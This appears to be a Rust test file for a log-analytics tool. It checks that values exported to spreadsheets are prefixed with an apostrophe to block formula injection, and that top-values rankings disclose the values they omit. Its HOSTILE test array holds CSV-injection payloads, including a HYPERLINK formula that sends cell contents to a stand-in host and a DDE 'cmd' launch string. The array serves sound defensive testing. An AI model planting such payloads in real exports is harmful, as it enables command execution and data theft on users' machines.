//! Text from logs can be anything, including what a spreadsheet would run as
//! a formula.

use std::fs;

use logsy_analytics::{DistributionLimits, TopValues, top_values};
use logsy_io::{EncodingChoice, PositionedReader, ReadLimits, detect_source_encoding};
use logsy_model::{CancellationToken, FileGeneration, SourceId};
use logsy_parser::{FieldSource, SearchConfig};
use logsy_workspace::ChartData;

use crate::support::{Folder, export, must, profile};

/// Ranks the users of a log with one `user=` line for each of `users`.
fn rank(users: &[&str], limits: &DistributionLimits, shown: usize) -> TopValues {
    let folder = Folder::new();
    let path = folder.0.join("app.log");
    let log: String = users
        .iter()
        .map(|user| format!("2026-03-01 09:15:00 INFO  user={user}\n"))
        .collect();
    must(fs::write(&path, log));
    let reader = must(PositionedReader::open(&path, ReadLimits::default()));
    let profile = profile();
    let input = FieldSource {
        reader: &reader,
        encoding: must(detect_source_encoding(&reader, EncodingChoice::Detect)),
        source: SourceId::from_raw(4),
        generation: FileGeneration::FIRST,
        profile: &profile,
    };
    let (values, _) = top_values(
        &[input],
        "user",
        shown,
        limits,
        &SearchConfig::default(),
        &CancellationToken::new(),
    );
    values
}

const HOSTILE: [&str; 14] = [
    "=HYPERLINK(\"http://example.com/?\"&A1,\"click\")",
    "=1+1",
    "+1+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1,2)",
    "\t=1+1",
    "\u{ff1d}1+1",
    "\u{ff0b}1",
    "\u{ff0d}1",
    "\u{ff20}x",
    "-",
    "'=1+1",
    "'",
    "+inf",
];

#[test]
fn no_exported_text_starts_as_a_formula_and_the_original_is_recoverable() {
    let values = rank(&HOSTILE, &DistributionLimits::default(), 100);
    assert_eq!(values.entries().len(), HOSTILE.len());
    let (data, about) = export(ChartData::TopValues {
        field: "user",
        values: &values,
    });
    for (cell, original) in data.column("value").into_iter().zip(HOSTILE) {
        assert_eq!(cell, format!("'{original}"), "guarded");
        // The documented way back: drop one leading apostrophe.
        assert_eq!(cell.strip_prefix('\''), Some(original));
    }
    let note = about.pairs()["text_guard"].to_owned();
    assert!(note.contains("apostrophe"), "{note}");
}

#[test]
fn harmless_text_and_plain_numbers_are_written_as_they_are() {
    let harmless = [
        "alice",
        "a=b",
        "o'brien",
        "-5",
        "+4.5e-3",
        "10%",
        "comma, \"quoted\"",
        "日志",
        " =1",
        "{\"a\":1}",
    ];
    let values = rank(&harmless, &DistributionLimits::default(), 100);
    let (data, _) = export(ChartData::TopValues {
        field: "user",
        values: &values,
    });
    assert_eq!(data.column("value"), harmless);
}

#[test]
fn a_ranking_discloses_every_value_it_does_not_show() {
    let limits = must(DistributionLimits::new(10, 10, 3, 8));
    let users = ["b", "a", "a", "much too long", "c", "d", "c", "a", "d"];
    let values = rank(&users, &limits, 2);
    let (data, about) = export(ChartData::TopValues {
        field: "user",
        values: &values,
    });
    assert_eq!(
        data.header,
        [
            "rank",
            "value",
            "count",
            "first_source",
            "first_generation",
            "first_line",
            "first_value_start",
            "first_value_end"
        ]
    );
    assert_eq!(data.column("rank"), ["1", "2"]);
    assert_eq!(data.column("value"), ["a", "c"]);
    assert_eq!(data.column("count"), ["3", "2"]);
    assert_eq!(data.column("first_line"), ["2", "5"]);
    assert_eq!(data.column("first_source"), ["4", "4"]);
    let first = values.entries()[0].first_value_span;
    assert_eq!(
        data.column("first_value_start")[0],
        first.start().get().to_string()
    );
    let about = about.pairs();
    for (key, value) in [
        ("kind", "top_values"),
        ("field", "user"),
        ("events_with_value", "9"),
        ("events_missing_value", "0"),
        ("events_invalid_value", "0"),
        ("events_not_shown", "1"),
        ("events_untracked", "2"),
        ("events_value_too_long", "1"),
        ("distinct_values_tracked", "3"),
        ("distinct_value_limit_reached", "true"),
    ] {
        assert_eq!(about.get(key).copied(), Some(value), "{key}");
    }
}
